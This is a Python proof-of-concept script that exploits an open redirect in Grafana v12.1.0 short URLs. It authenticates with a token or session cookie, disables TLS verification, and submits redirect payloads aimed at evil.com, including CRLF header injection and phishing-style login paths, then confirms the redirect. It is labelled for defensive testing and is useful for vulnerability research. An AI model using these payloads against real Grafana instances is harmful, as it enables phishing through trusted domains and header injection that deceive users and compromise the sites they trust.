#!/usr/bin/env python3
"""
VULN-004: Grafana Open Redirect via Short URLs
Grafana v12.1.0 - /goto/:uid allows redirect to external domains

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def test_open_redirect(base_url, auth_token):
    """Test open redirect via short URL creation"""
    session = requests.Session()
    session.verify = False

    if auth_token.startswith("glsa_"):
        session.headers["Authorization"] = f"Bearer {auth_token}"
    else:
        session.cookies.set("grafana_session", auth_token)

    # Test payloads for open redirect
    payloads = [
        "//evil.com/phishing",
        "//evil.com%2F%2F",
        "/%0d%0aLocation:%20http://evil.com",
        "/\\evil.com",
        "//evil.com/grafana-login",
    ]

    print("=== Grafana Open Redirect via Short URLs PoC ===\n")

    for payload in payloads:
        r = session.post(
            f"{base_url}/api/short-urls",
            json={"path": payload},
        )

        if r.status_code == 200:
            uid = r.json().get("uid", "unknown")
            url = r.json().get("url", "unknown")
            print(f"[+] CREATED: {base_url}/goto/{uid}")
            print(f"    Payload: {payload}")
            print(f"    Redirect URL: {url}")

            # Verify redirect
            verify = session.get(
                f"{base_url}/goto/{uid}",
                allow_redirects=False,
            )
            if verify.status_code in (301, 302, 307):
                location = verify.headers.get("Location", "")
                print(f"    [!] Redirects to: {location}")
                if "evil.com" in location:
                    print(f"    [VULNERABLE] Open redirect confirmed!")
            print()
        else:
            print(f"[-] Failed for payload '{payload}': HTTP {r.status_code}")


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 open_redirect_shorturl.py <grafana_url> <api_key|session>")
        sys.exit(1)

    test_open_redirect(sys.argv[1], sys.argv[2])
